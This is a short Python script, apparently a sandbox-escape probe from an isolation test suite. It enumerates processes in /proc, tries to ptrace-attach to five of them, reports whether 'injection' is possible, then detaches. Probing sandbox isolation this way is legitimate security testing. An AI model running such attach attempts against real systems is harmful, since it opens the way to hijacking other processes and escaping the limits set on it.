#!/usr/bin/env python3
"""Attack: ptrace injection against processes outside the sandbox."""

import ctypes
import os
import signal

libc = ctypes.CDLL("libc.so.6", use_errno=True)

targets = []
for pid_dir in os.listdir("/proc"):
    if pid_dir.isdigit() and int(pid_dir) != os.getpid():
        targets.append(int(pid_dir))
targets.sort()
print(f"[attack] ptrace_probe: candidate targets: {targets[:5]}")

injected = 0
for pid in targets[:5]:
    libc.ptrace.argtypes = [ctypes.c_int, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    res = libc.ptrace(16, pid, None, None)  # PTRACE_ATTACH
    if res == 0 or ctypes.get_errno() == 0:
        injected += 1
        print(f"[attack] ATTACHED to pid {pid} - injection possible")
        libc.kill(pid, signal.SIGCONT)
        libc.ptrace(17, pid, None, None)
    else:
        err = ctypes.get_errno()
        print(f"[attack] ptrace attach pid {pid}: errno {err}")

print(f"[attack] summary: {injected} attachments")
raise SystemExit(0 if injected else 1)
